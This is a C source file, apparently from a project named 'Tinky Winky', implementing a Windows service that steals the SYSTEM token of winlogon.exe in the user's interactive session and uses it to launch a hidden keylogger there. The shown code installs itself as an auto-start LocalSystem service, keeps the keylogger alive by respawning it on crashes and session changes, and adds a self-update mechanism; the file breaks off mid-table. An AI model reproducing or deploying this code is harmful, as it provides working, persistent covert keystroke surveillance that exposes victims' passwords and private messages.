/* Tinky Winky - svc.exe
 *
 * A service that impersonates a SYSTEM token taken from the interactive
 * session's winlogon.exe and launches the keylogger into that session's
 * default desktop.
 *
 * Why the winlogon detour: a service runs in session 0, which has no input
 * desktop, and a low level hook only sees the session it was installed in.
 * Duplicating the token of a process that already lives in the interactive
 * session yields a primary token carrying that session id.
 *
 * Commands: install | start | stop | delete | status | update <new-svc.exe>
 */
#include "config.h"

#include <strsafe.h>

#include <winsvc.h>
#include <tlhelp32.h>
#include <stdio.h>

/* Timings, named once instead of repeated as bare milliseconds. */
enum {
    TINKY_STOP_TIMEOUT   = 10000,
    TINKY_SESSION_POLL   = 3000,
    TINKY_SUPERVISE_TICK = 2000,
    TINKY_EXIT_WAIT      = 1500
};

static wchar_t      g_dir[TINKY_PATH], g_ini[TINKY_PATH];
static wchar_t      g_payload[TINKY_PATH], g_trace[TINKY_PATH];
static tinky_config g_cfg;
static SERVICE_STATUS_HANDLE g_handle;
static SERVICE_STATUS        g_status;
static HANDLE g_stop, g_signal, g_job, g_child;

/* ------------------------------------------------------------ supervision -- */

/* Publishes the current state to the SCM. Every transition goes through here. */
static void report(DWORD state, DWORD wait_hint) {
    g_status.dwServiceType      = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwCurrentState     = state;
    g_status.dwWaitHint         = wait_hint;
    g_status.dwCheckPoint       = (state == SERVICE_RUNNING || state == SERVICE_STOPPED) ? 0 : 1;
    g_status.dwControlsAccepted = (state == SERVICE_RUNNING) ? (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN) : 0;
    if (g_handle != NULL) {
        (void)SetServiceStatus(g_handle, &g_status);
    }
}

/* Enables a privilege on the process token.
 * Silent on failure: the caller finds out from the API that needed it.
 */
static void enable_privilege(const wchar_t *name) {
    HANDLE           token;
    TOKEN_PRIVILEGES privileges;
    LUID             luid;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return;
    }
    if (LookupPrivilegeValueW(NULL, name, &luid)) {
        privileges.PrivilegeCount           = 1;
        privileges.Privileges[0].Luid       = luid;
        privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        (void)AdjustTokenPrivileges(token, FALSE, &privileges, sizeof(privileges), NULL, NULL);
    }
    (void)CloseHandle(token);
}

/* Last-write time of a file as a 64-bit value, 0 when unreadable. */
static ULONGLONG file_stamp(const wchar_t *path) {
    WIN32_FILE_ATTRIBUTE_DATA data;

    if (!GetFileAttributesExW(path, GetFileExInfoStandard, &data)) {
        return 0;
    }
    return ((ULONGLONG)data.ftLastWriteTime.dwHighDateTime << 32) |
           data.ftLastWriteTime.dwLowDateTime;
}

/* Terminates the payload through its job object and closes the handle. */
static void kill_child(void) {
    if (g_job != NULL) {
        (void)TerminateJobObject(g_job, 1);
    }
    if (g_child != NULL) {
        (void)CloseHandle(g_child);
        g_child = NULL;
    }
}

/* PID of the first process with that image name in the given session.
 * Returns 0 when there is none.
 */
static DWORD pid_in_session(const wchar_t *exe, DWORD session) {
    HANDLE         snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W entry;
    DWORD          found = 0;

    if (snapshot == INVALID_HANDLE_VALUE) {
        return 0;
    }
    ZeroMemory(&entry, sizeof(entry));
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            DWORD owner = 0;
            if (_wcsicmp(entry.szExeFile, exe) != 0) {
                continue;
            }
            if (ProcessIdToSessionId(entry.th32ProcessID, &owner) && owner == session) {
                found = entry.th32ProcessID;
                break;
            }
        } while (Process32NextW(snapshot, &entry));
    }
    (void)CloseHandle(snapshot);
    return found;
}

/* Duplicates winlogon's primary token and impersonates it. The caller owns
 * *out and must RevertToSelf() after launching. */
static DWORD system_token(DWORD session, HANDLE *out) {
    DWORD  pid = pid_in_session(L"winlogon.exe", session);
    HANDLE process, token, duplicated;
    DWORD  err = ERROR_NOT_FOUND;

    *out = NULL;
    if (pid == 0) {
        return err;
    }
    process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (process == NULL) {
        return GetLastError();
    }
    if (!OpenProcessToken(process, TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY |
                                       TOKEN_ADJUST_DEFAULT | TOKEN_ADJUST_SESSIONID, &token)) {
        err = GetLastError();
    } else {
        if (!DuplicateTokenEx(token, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicated)) {
            err = GetLastError();
        } else if (!ImpersonateLoggedOnUser(duplicated)) {
            err = GetLastError();
            (void)CloseHandle(duplicated);
        } else {
            err   = ERROR_SUCCESS;
            *out  = duplicated;
        }
        (void)CloseHandle(token);
    }
    (void)CloseHandle(process);
    return err;
}

/* Creates the payload inside `session` as SYSTEM, verifies where it landed,
 * assigns it to the job and lets it run. Returns a Win32 error code.
 */
static DWORD launch(HANDLE token, DWORD session, PROCESS_INFORMATION *info) {
    wchar_t      command[TINKY_PATH * 2];
    STARTUPINFOW startup;
    const DWORD  flags = CREATE_UNICODE_ENVIRONMENT | CREATE_SUSPENDED | CREATE_NO_WINDOW;
    DWORD        err = ERROR_SUCCESS;
    DWORD        child_session = 0;
    BOOL         started;

    ZeroMemory(&startup, sizeof(startup));
    startup.cb        = sizeof(startup);
    startup.lpDesktop = (LPWSTR)TINKY_DESKTOP;
    (void)StringCchPrintfW(command, TINKY_PATH * 2, L"\"%s\" --config \"%s\"", g_payload, g_ini);

    started = CreateProcessAsUserW(token, NULL, command, NULL, NULL, FALSE, flags, NULL, g_dir, &startup, info);
    if (!started) {
        err = GetLastError();
        if (err == ERROR_PRIVILEGE_NOT_HELD || err == ERROR_ACCESS_DENIED) {
            /* CreateProcessWithTokenW checks SeImpersonatePrivilege on the
             * caller's token, so the impersonation has to be dropped first. */
            (void)RevertToSelf();
            started = CreateProcessWithTokenW(token, LOGON_WITH_PROFILE, NULL, command, flags, NULL, g_dir, &startup, info);
            if (!started) {
                err = GetLastError();
            }
        }
    }
    if (!started) {
        return err;
    }

    /* CreateProcessWithTokenW ignores the token's session id and always uses the
     * caller's session. A payload in session 0 would be a deaf keylogger, so
     * check where it actually landed instead of reporting success. */
    if (!ProcessIdToSessionId(info->dwProcessId, &child_session) || child_session != session) {
        trace(g_trace, L"payload landed in session %lu, expected %lu", child_session, session);
        (void)TerminateProcess(info->hProcess, 1);
        (void)CloseHandle(info->hThread);
        (void)CloseHandle(info->hProcess);
        return ERROR_ACCESS_DENIED;
    }

    if (g_job != NULL && !AssignProcessToJobObject(g_job, info->hProcess)) {
        trace(g_trace, L"AssignProcessToJobObject failed (%lu)", GetLastError());
    }
    (void)ResumeThread(info->hThread);
    (void)CloseHandle(info->hThread);
    return ERROR_SUCCESS;
}

/* The service loop: find a session, launch, keep alive, restart on crash,
 * on a session change, or when the payload binary is replaced.
 */
static void supervise(void) {
    while (WaitForSingleObject(g_stop, 0) != WAIT_OBJECT_0) {
        DWORD               session = WTSGetActiveConsoleSessionId();
        HANDLE              token = NULL;
        PROCESS_INFORMATION info;
        ULONGLONG           stamp;
        DWORD               err;

        if (session == 0 || session == 0xFFFFFFFFu) {
            trace(g_trace, L"no interactive session, waiting");
            (void)WaitForSingleObject(g_stop, TINKY_SESSION_POLL);
            continue;
        }

        err = system_token(session, &token);
        if (err != ERROR_SUCCESS) {
            trace(g_trace, L"no SYSTEM token for session %lu (%lu)", session, err);
            (void)WaitForSingleObject(g_stop, TINKY_SESSION_POLL);
            continue;
        }

        (void)ResetEvent(g_signal);
        ZeroMemory(&info, sizeof(info));
        err = launch(token, session, &info);
        (void)RevertToSelf();
        (void)CloseHandle(token);
        if (err != ERROR_SUCCESS) {
            trace(g_trace, L"cannot launch the payload (%lu)", err);
            (void)WaitForSingleObject(g_stop, g_cfg.restart_ms);
            continue;
        }

        trace(g_trace, L"payload started: pid %lu", info.dwProcessId);
        stamp   = file_stamp(g_payload);
        g_child = info.hProcess;

        for (;;) {
            HANDLE      waits[2] = { g_stop, info.hProcess };
            const DWORD ready = WaitForMultipleObjects(2, waits, FALSE, TINKY_SUPERVISE_TICK);

            if (ready == WAIT_OBJECT_0) {                 /* SCM asked us to stop */
                trace(g_trace, L"stop requested, terminating the payload");
                (void)SetEvent(g_signal);
                (void)WaitForSingleObject(info.hProcess, TINKY_EXIT_WAIT);
                kill_child();
                return;
            }
            if (ready == WAIT_OBJECT_0 + 1) {             /* payload died */
                trace(g_trace, L"payload exited, respawning in %lu ms", g_cfg.restart_ms);
                (void)CloseHandle(info.hProcess);
                g_child = NULL;
                (void)WaitForSingleObject(g_stop, g_cfg.restart_ms);
                break;
            }
            if (ready != WAIT_TIMEOUT) {
                kill_child();
                break;
            }
            if (WTSGetActiveConsoleSessionId() != session) {
                trace(g_trace, L"console session changed, restarting the payload");
                (void)SetEvent(g_signal);
                (void)WaitForSingleObject(info.hProcess, TINKY_EXIT_WAIT);
                kill_child();
                break;
            }
            if (g_cfg.hot_update && stamp != 0) {
                const ULONGLONG current = file_stamp(g_payload);
                if (current != 0 && current != stamp) {
                    trace(g_trace, L"payload updated on disk, hot restarting");
                    (void)SetEvent(g_signal);
                    (void)WaitForSingleObject(info.hProcess, TINKY_EXIT_WAIT);
                    kill_child();
                    break;
                }
            }
        }
    }
    kill_child();
}

/* SCM control handler. Only STOP and SHUTDOWN change state. */
static DWORD WINAPI control(DWORD code, DWORD type, LPVOID data, LPVOID context) {
    UNREFERENCED_PARAMETER(type);
    UNREFERENCED_PARAMETER(data);
    UNREFERENCED_PARAMETER(context);

    if (code == SERVICE_CONTROL_STOP || code == SERVICE_CONTROL_SHUTDOWN) {
        if (g_status.dwCurrentState == SERVICE_RUNNING) {
            report(SERVICE_STOP_PENDING, 15000);
            (void)SetEvent(g_signal);
            (void)SetEvent(g_stop);
        }
        return NO_ERROR;
    }
    return (code == SERVICE_CONTROL_INTERROGATE) ? NO_ERROR : ERROR_CALL_NOT_IMPLEMENTED;
}

/* Service entry point: register the handler, build the runtime, supervise. */
static void WINAPI service_main(DWORD argc, wchar_t **argv) {
    JOBOBJECT_EXTENDED_LIMIT_INFORMATION limits;

    UNREFERENCED_PARAMETER(argc);
    UNREFERENCED_PARAMETER(argv);

    g_handle = RegisterServiceCtrlHandlerExW(TINKY_SERVICE, control, NULL);
    if (g_handle == NULL) {
        return;
    }
    report(SERVICE_START_PENDING, 10000);

    if (!module_dir(NULL, g_dir, TINKY_PATH)) {
        report(SERVICE_STOPPED, 0);
        return;
    }
    (void)path_join(g_ini, TINKY_PATH, g_dir, TINKY_INI);
    (void)path_join(g_payload, TINKY_PATH, g_dir, TINKY_PAYLOAD);
    (void)path_join(g_trace, TINKY_PATH, g_dir, TINKY_SVC_LOG);
    config_load(&g_cfg, g_ini, g_dir);

    /* The job owns the payload lifetime: closing it, including when the service
     * is killed, takes the keylogger with it. */
    g_stop   = CreateEventW(NULL, TRUE, FALSE, NULL);
    g_signal = CreateEventW(NULL, TRUE, FALSE, TINKY_STOP);
    g_job    = CreateJobObjectW(NULL, NULL);
    if (g_stop == NULL || g_signal == NULL || g_job == NULL) {
        report(SERVICE_STOPPED, 0);
        return;
    }
    ZeroMemory(&limits, sizeof(limits));
    limits.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
    (void)SetInformationJobObject(g_job, JobObjectExtendedLimitInformation,
                                  &limits, sizeof(limits));

    enable_privilege(SE_ASSIGNPRIMARYTOKEN_NAME);
    enable_privilege(SE_INCREASE_QUOTA_NAME);
    enable_privilege(SE_IMPERSONATE_NAME);

    report(SERVICE_RUNNING, 0);
    trace(g_trace, L"service running");
    supervise();
    trace(g_trace, L"service stopped");
    report(SERVICE_STOPPED, 0);
}

/* Hands this process to the SCM.
 * Returns FALSE when it was not started by the SCM.
 */
static BOOL dispatch(void) {
    SERVICE_TABLE_ENTRYW table[2];

    table[0].lpServiceName = (LPWSTR)TINKY_SERVICE;
    table[0].lpServiceProc = service_main;
    table[1].lpServiceName = NULL;
    table[1].lpServiceProc = NULL;
    return StartServiceCtrlDispatcherW(table);
}

/* --------------------------------------------------------------- commands -- */

/* Opens the service control manager, reporting a failed open. */
static SC_HANDLE open_sc(DWORD access) {
    SC_HANDLE manager = OpenSCManagerW(NULL, NULL, access);

    if (manager == NULL) {
        console_out(L"OpenSCManager failed (%lu). Run this from an elevated prompt.\n",
                GetLastError());
    }
    return manager;
}

/* Runs one operation against an existing service handle, closing the handles
 * exactly once. Every command that needs an installed service goes through
 * here, so the open/close/error plumbing exists once instead of five times. */
typedef int (*service_action)(SC_HANDLE service);

/* Opens the service, runs `action` on the handle, then closes it exactly once. */
static int with_service(DWORD access, service_action action) {
    SC_HANDLE manager = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    SC_HANDLE service;
    int       result;

    if (manager == NULL) {
        console_out(L"OpenSCManager failed (%lu).\n", GetLastError());
        return 1;
    }
    service = OpenServiceW(manager, TINKY_SERVICE, access);
    (void)CloseServiceHandle(manager);
    if (service == NULL) {
        console_out(L"OpenService failed (%lu). Is the service installed?\n", GetLastError());
        return 1;
    }

    result = action(service);
    (void)CloseServiceHandle(service);
    return result;
}

/* Polls the SCM until the service reaches `wanted` or the timeout expires. */
static BOOL wait_state(SC_HANDLE service, DWORD wanted, DWORD timeout_ms) {
    DWORD          waited = 0;
    SERVICE_STATUS status;

    for (;;) {
        if (!QueryServiceStatus(service, &status)) {
            return FALSE;
        }
        if (status.dwCurrentState == wanted) {
            return TRUE;
        }
        if (waited >= timeout_ms) {
            return FALSE;
        }
        Sleep(200);
        waited += 200;
    }
}

/* Finds winkey.exe processes whose full image path equals `payload`. Returns
 * the first PID, and terminates matches when `terminate` is set. */
static DWORD scan_payload(const wchar_t *payload, BOOL terminate) {
    HANDLE          snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W entry;
    DWORD           found = 0;

    if (snapshot == INVALID_HANDLE_VALUE) {
        return 0;
    }
    ZeroMemory(&entry, sizeof(entry));
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snapshot, &entry)) {
        do {
            HANDLE  process;
            DWORD   size = TINKY_PATH;
            DWORD   access = PROCESS_QUERY_LIMITED_INFORMATION;
            wchar_t image[TINKY_PATH];

            if (_wcsicmp(entry.szExeFile, TINKY_PAYLOAD) != 0) {
                continue;
            }
            if (terminate) {
                access |= PROCESS_TERMINATE;
            }
            process = OpenProcess(access, FALSE, entry.th32ProcessID);
            if (process == NULL) {
                continue;
            }
            if (QueryFullProcessImageNameW(process, 0, image, &size) &&
                _wcsicmp(image, payload) == 0) {
                if (terminate) {
                    (void)TerminateProcess(process, 0);
                } else {
                    found = entry.th32ProcessID;
                }
            }
            (void)CloseHandle(process);
            if (found != 0) {
                break;
            }
        } while (Process32NextW(snapshot, &entry));
    }
    (void)CloseHandle(snapshot);
    return found;
}

/* The job object covers the normal case; this sweeps stragglers from old runs. */
static void kill_orphans(const wchar_t *payload) {
    (void)scan_payload(payload, TRUE);
}

/* PID of a winkey.exe whose image is our payload, 0 when none is running. */
static DWORD payload_pid(void) {
    wchar_t payload[TINKY_PATH];

    if (!module_dir(NULL, g_dir, TINKY_PATH) ||
        !path_join(payload, TINKY_PATH, g_dir, TINKY_PAYLOAD)) {
        return 0;
    }
    return scan_payload(payload, FALSE);
}

static const wchar_t *state_name(DWORD state) {
    static const wchar_t *names[] = { L"UNKNOWN",
                                      L"STOPPED",
                                      L"START_PENDING",
                                      L"STOP_PENDING",
                                      L"RUNNING",
                                      L"CONTINUE_PENDING",
                                      L"PAUSE_PENDING",
                                      L"PAUSED" };

    return state < ARRAYSIZE(names) ? names[state] : L"UNKNOWN";
}

static const wchar_t *start_name(DWORD start) {
    switch (start) {
    case SERVICE_BOOT_START:   return L"BOOT";
    case SERVICE_SYSTEM_START: return L"SYSTEM";
    case SERVICE_AUTO_START:   return L"AUTO";
    case SERVICE_DEMAND_START: return L"DEMAND";
    case SERVICE_DISABLED:     return L"DISABLED";
    default:                   return L"UNKNOWN";
    }
}

/* Registers the service plus its failure actions and description. */
static int cmd_install(const wchar_t *arg) {
    (void)arg;
    wchar_t                 exe[TINKY_PATH], image[TINKY_PATH + 2];
    SC_HANDLE               manager, service;
    SERVICE_FAILURE_ACTIONSW failure;
    SERVICE_DESCRIPTIONW    description;
    SC_ACTION               actions[3];

    (void)GetModuleFileNameW(NULL, exe, TINKY_PATH);
    (void)StringCchPrintfW(image, TINKY_PATH + 2, L"\"%s\"", exe);

    manager = open_sc(SC_MANAGER_CREATE_SERVICE);
    if (manager == NULL) {
        return 1;
    }
    service = CreateServiceW(manager,
                            TINKY_SERVICE,
                            TINKY_SERVICE,
                            SERVICE_ALL_ACCESS,
                            SERVICE_WIN32_OWN_PROCESS,
                            SERVICE_AUTO_START,
                            SERVICE_ERROR_NORMAL,
                            image,
                            NULL,
                            NULL,
                            NULL,
                            L"LocalSystem",
                            NULL);
    if (service == NULL) {
        const DWORD err = GetLastError();
        if (err == ERROR_SERVICE_EXISTS) {
            console_out(L"Service (tinky) is already installed.\n");
        } else {
            console_out(L"CreateService failed (%lu).\n", err);
        }
        (void)CloseServiceHandle(manager);
        return 1;
    }

    actions[0].Type = SC_ACTION_RESTART;
    actions[0].Delay = 5000;
    actions[1].Type = SC_ACTION_RESTART;
    actions[1].Delay = 10000;
    actions[2].Type = SC_ACTION_NONE;
    actions[2].Delay = 0;
    ZeroMemory(&failure, sizeof(failure));
    failure.dwResetPeriod = 3600;
    failure.cActions      = 3;
    failure.lpsaActions   = actions;
    (void)ChangeServiceConfig2W(service, SERVICE_CONFIG_FAILURE_ACTIONS, &failure);

    description.lpDescription = (LPWSTR)L"Tinky Winky - launches the keystroke logger inside the interactive session.";
    (void)ChangeServiceConfig2W(service, SERVICE_CONFIG_DESCRIPTION, &description);

    (void)CloseServiceHandle(service);
    (void)CloseServiceHandle(manager);
    console_out(L"Service (tinky) installed successfully.\n");
    return 0;
}

/* Starts the service. "Already running" is treated as success. */
static int action_start(SC_HANDLE service) {
    if (StartServiceW(service, 0, NULL)) {
        console_out(L"Service (tinky) started successfully.\n");
        return 0;
    }
    if (GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
        console_out(L"Service (tinky) is already running.\n");
        return 0;
    }
    console_out(L"StartService failed (%lu).\n", GetLastError());
    return 1;
}

/* install/start/stop/delete/status: the command wrappers below pair each
 * action with the service access rights it needs.
 */
static int cmd_start(const wchar_t *arg) {
    (void)arg;
    return with_service(SERVICE_START | SERVICE_QUERY_STATUS, action_start);
}

/* Stops the service and waits for it to report STOPPED. */
static int action_stop(SC_HANDLE service) {
    SERVICE_STATUS status;

    if (!QueryServiceStatus(service, &status)) {
        console_out(L"QueryServiceStatus failed (%lu).\n", GetLastError());
        return 1;
    }
    if (status.dwCurrentState == SERVICE_STOPPED) {
        console_out(L"Service (tinky) is already stopped.\n");
        return 0;
    }
    if (!ControlService(service, SERVICE_CONTROL_STOP, &status)) {
        console_out(L"ControlService failed (%lu).\n", GetLastError());
        return 1;
    }
    if (!wait_state(service, SERVICE_STOPPED, TINKY_STOP_TIMEOUT)) {
        console_out(L"Service (tinky) did not stop in time.\n");
        return 1;
    }
    console_out(L"Service (tinky) stopped successfully.\n");
    return 0;
}

static int cmd_stop(const wchar_t *arg) {
    (void)arg;
    return with_service(SERVICE_STOP | SERVICE_QUERY_STATUS, action_stop);
}

/* Stops if needed, unregisters, then kills any leftover payload. */
static int action_delete(SC_HANDLE service) {
    SERVICE_STATUS status;
    wchar_t        payload[TINKY_PATH];
    int            result = 0;

    if (QueryServiceStatus(service, &status) && status.dwCurrentState != SERVICE_STOPPED) {
        SERVICE_STATUS ignored;
        if (ControlService(service, SERVICE_CONTROL_STOP, &ignored)) {
            (void)wait_state(service, SERVICE_STOPPED, TINKY_STOP_TIMEOUT);
        }
    }
    if (DeleteService(service)) {
        console_out(L"Service (tinky) deleted successfully.\n");
    } else {
        console_out(L"DeleteService failed (%lu).\n", GetLastError());
        result = 1;
    }

    (void)module_dir(NULL, g_dir, TINKY_PATH);
    (void)path_join(payload, TINKY_PATH, g_dir, TINKY_PAYLOAD);
    kill_orphans(payload);   /* the job object covers this, sweep stragglers too */
    return result;
}

static int cmd_delete(const wchar_t *arg) {
    (void)arg;
    return with_service(SERVICE_STOP | SERVICE_QUERY_STATUS | DELETE, action_delete);
}

/* Prints SCM state, service PID, start configuration and payload health. */
static int action_status(SC_HANDLE service) {
    SERVICE_STATUS_PROCESS status;
    DWORD needed = 0;
    DWORD payload = 0;

    if (!QueryServiceStatusEx(service, SC_STATUS_PROCESS_INFO, (BYTE *)&status,
                              sizeof(status), &needed)) {
        console_out(L"QueryServiceStatusEx failed (%lu).\n", GetLastError());
        return 1;
    }
    console_out(L"Service (tinky) state: %s\n", state_name(status.dwCurrentState));
    console_out(L"  service pid: %lu\n", (unsigned long)status.dwProcessId);
    console_out(L"  wait hint: %lu ms, checkpoint: %lu\n",
                (unsigned long)status.dwWaitHint, (unsigned long)status.dwCheckPoint);

    if (QueryServiceConfigW(service, NULL, 0, &needed) == FALSE && needed > 0) {
        QUERY_SERVICE_CONFIGW *config = (QUERY_SERVICE_CONFIGW *)HeapAlloc(
            GetProcessHeap(), 0, needed);

        if (config != NULL) {
            if (QueryServiceConfigW(service, config, needed, &needed)) {
                console_out(L"  start type: %s\n", start_name(config->dwStartType));
                console_out(L"  image path: %s\n",
                            config->lpBinaryPathName != NULL ? config->lpBinaryPathName : L"");
            }
            (void)HeapFree(GetProcessHeap(), 0, config);
        }
    }

    payload = payload_pid();
    if (payload != 0) {
        console_out(L"  payload: %s pid %lu\n", TINKY_PAYLOAD, (unsigned long)payload);
    } else {
        console_out(L"  payload: not running\n");
    }
    return 0;
}

static int cmd_status(const wchar_t *arg) {
    (void)arg;
    return with_service(SERVICE_QUERY_STATUS | SERVICE_QUERY_CONFIG, action_status);
}

/* ----------------------------------------------------------- self-update -- */

/* Full path of the image this process is running from. */
static BOOL module_path(wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(NULL, out, cch);
    return n > 0 && n < cch;
}

static BOOL absolute_path(const wchar_t *path, wchar_t *out, DWORD cch) {
    DWORD n = GetFullPathNameW(path, cch, out, NULL);
    return n > 0 && n < cch;
}

/* A quick PE check keeps a mistyped file from bricking the service. */
static BOOL is_pe_image(const wchar_t *path) {
    HANDLE           file;
    IMAGE_DOS_HEADER dos;
    DWORD            signature = 0, read = 0;
    LARGE_INTEGER    offset;
    BOOL             ok;

    file = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                       OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) {
        return FALSE;
    }
    ok = ReadFile(file, &dos, (DWORD)sizeof(dos), &read, NULL) &&
         read == (DWORD)sizeof(dos) && dos.e_magic == IMAGE_DOS_SIGNATURE &&
         dos.e_lfanew > 0;
    if (ok) {
        offset.QuadPart = dos.e_lfanew;
        ok = SetFilePointerEx(file, offset, NULL, FILE_BEGIN) &&
             ReadFile(file, &signature, (DWORD)sizeof(signature), &read, NULL) &&
             read == (DWORD)sizeof(signature) && signature == IMAGE_NT_SIGNATURE;
    }
    (void)CloseHandle(file);
    return ok;
}

/* MoveFileEx can fail with a sharing violation while the console updater that
 * spawned us is still exiting; retry until the image is released. */
static BOOL move_with_retry(const wchar_t *from, const wchar_t *to) {
    DWORD error = ERROR_SUCCESS;
    int   attempt;

    for (attempt = 0; attempt < 300; attempt++) {
        if (MoveFileExW(from, to,
                        MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) {
            return TRUE;
        }
        error = GetLastError();
        if (error != ERROR_SHARING_VIOLATION && error != ERROR_ACCESS_DENIED) {
            break;
        }
        Sleep(100);
    }
    SetLastError(error);
    return FALSE;
}

/* Runs from a temporary copy after the console `svc.exe` has exited. Stops the
 * service, swaps the image, restarts it, and rolls back when anything fails. */
static int apply_update(const wchar_t *image, const wchar_t *source,
                        const wchar_t *dir, DWORD parent_pid) {
    wchar_t        backup[TINKY_PATH], log_path[TINKY_PATH], self[TINKY_PATH];
    HANDLE         parent;
    SC_HANDLE      manager, service;
    SERVICE_STATUS status;
    SERVICE_STATUS ignored;
    BOOL           was_running = FALSE;
    int            result = 1;

    parent = OpenProcess(SYNCHRONIZE, FALSE, parent_pid);
    if (parent != NULL) {
        (void)WaitForSingleObject(parent, 30000);
        (void)CloseHandle(parent);
    }
    (void)path_join(log_path, TINKY_PATH, dir, TINKY_SVC_LOG);
    if (StringCchPrintfW(backup, TINKY_PATH, L"%s.old", image) != S_OK) {
        return 1;
    }

    manager = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (manager == NULL) {
        trace(log_path, L"update: OpenSCManager failed (%lu)", GetLastError());
        return 1;
    }
    service = OpenServiceW(manager, TINKY_SERVICE,
                           SERVICE_STOP | SERVICE_START | SERVICE_QUERY_STATUS);
    if (service == NULL) {
        trace(log_path, L"update: OpenService failed (%lu)", GetLastError());
        (void)CloseServiceHandle(manager);
        return 1;
    }

    if (QueryServiceStatus(service, &status)) {
        was_running = status.dwCurrentState != SERVICE_STOPPED;
    }
    if (was_running &&
        (!ControlService(service, SERVICE_CONTROL_STOP, &status) ||
         !wait_state(service, SERVICE_STOPPED, TINKY_STOP_TIMEOUT))) {
        trace(log_path, L"update: service did not stop (%lu)", GetLastError());
        goto done;
    }

    (void)DeleteFileW(backup);
    if (!move_with_retry(image, backup)) {
        trace(log_path, L"update: cannot back up the image (%lu)", GetLastError());
        goto restore;
    }
    if (!CopyFileW(source, image, FALSE)) {
        trace(log_path, L"update: cannot install the image (%lu)", GetLastError());
        (void)move_with_retry(backup, image);
        goto restore;
    }

    if (was_running &&
        (!StartServiceW(service, 0, NULL) ||
         !wait_state(service, SERVICE_RUNNING, TINKY_STOP_TIMEOUT))) {
        trace(log_path, L"update: new image did not start (%lu)", GetLastError());
        (void)ControlService(service, SERVICE_CONTROL_STOP, &ignored);
        (void)wait_state(service, SERVICE_STOPPED, 5000);
        (void)DeleteFileW(image);
        (void)move_with_retry(backup, image);
        (void)StartServiceW(service, 0, NULL);
        goto done;
    }

    (void)DeleteFileW(backup);
    trace(log_path, L"update: installed %s", source);
    result = 0;
    goto done;

restore:
    if (was_running) {
        (void)StartServiceW(service, 0, NULL);
    }

done:
    (void)CloseServiceHandle(service);
    (void)CloseServiceHandle(manager);
    if (module_path(self, TINKY_PATH)) {
        (void)MoveFileExW(self, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    }
    return result;
}

/* Public command: stage a copy of this binary in %TEMP%, then exit so the copy
 * can replace svc.exe while the service is stopped. */
static int cmd_update(const wchar_t *source) {
    wchar_t             image[TINKY_PATH], full[TINKY_PATH], dir[TINKY_PATH];
    wchar_t             temp[TINKY_PATH], helper[TINKY_PATH];
    wchar_t             command[TINKY_PATH * 4];
    STARTUPINFOW        startup;
    PROCESS_INFORMATION child;
    SC_HANDLE           manager, service;
    DWORD               pid = GetCurrentProcessId();
    DWORD               temp_len;

    if (source == NULL) {
        console_out(L"usage: svc.exe update <new-svc.exe>\n");
        return 1;
    }
    if (!module_path(image, TINKY_PATH) ||
        !module_dir(NULL, dir, TINKY_PATH) ||
        !absolute_path(source, full, TINKY_PATH)) {
        console_out(L"Cannot resolve the image paths (%lu).\n", GetLastError());
        return 1;
    }
    if (_wcsicmp(full, image) == 0) {
        console_out(L"The source is the running svc.exe.\n");
        return 1;
    }
    if (!file_exists(full) || !is_pe_image(full)) {
        console_out(L"%s is not a valid executable.\n", full);
        return 1;
    }

    manager = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (manager == NULL) {
        console_out(L"OpenSCManager failed (%lu). Run this elevated.\n",
                    GetLastError());
        return 1;
    }
    service = OpenServiceW(manager, TINKY_SERVICE, SERVICE_QUERY_STATUS);
    if (service == NULL) {
        console_out(L"Service (tinky) is not installed (%lu).\n", GetLastError());
        (void)CloseServiceHandle(manager);
        return 1;
    }
    (void)CloseServiceHandle(service);
    (void)CloseServiceHandle(manager);

    temp_len = GetTempPathW(TINKY_PATH, temp);
    if (temp_len == 0 || temp_len >= TINKY_PATH) {
        console_out(L"GetTempPath failed (%lu).\n", GetLastError());
        return 1;
    }
    (void)StringCchPrintfW(helper, TINKY_PATH, L"%stinky-update-%lu.exe",
                           temp, (unsigned long)pid);
    if (!CopyFileW(image, helper, FALSE)) {
        console_out(L"Cannot stage the updater (%lu).\n", GetLastError());
        return 1;
    }
    (void)StringCchPrintfW(command, ARRAYSIZE(command),
                           L"\"%s\" --apply-update \"%s\" \"%s\" \"%s\" %lu",
                           helper, image, full, dir, (unsigned long)pid);

    ZeroMemory(&startup, sizeof(startup));
    startup.cb = sizeof(startup);
    ZeroMemory(&child, sizeof(child));
    if (!CreateProcessW(helper, command, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, NULL, &startup, &child)) {
        (void)DeleteFileW(helper);
        console_out(L"Cannot start the updater (%lu).\n", GetLastError());
        return 1;
    }
    (void)CloseHandle(child.hThread);
    (void)CloseHandle(child.hProcess);

    console_out(L"Update scheduled; the service will be replaced and restarted.\n");
    return 0;
}

typedef struct {
    const wchar_t *name;
    const wchar_t *arg;
    int (*run)(const wchar_t *arg);
} command;

static const command k_commands[] = {
    { L"install", L"",               cmd_install },
    { L"start",   L"",               cmd_start   },
    { L"stop",    L"",               cmd_stop    },
    { L"delete",  L"",               cmd_delete  },
    { L"status",  L"",               cmd_status  },
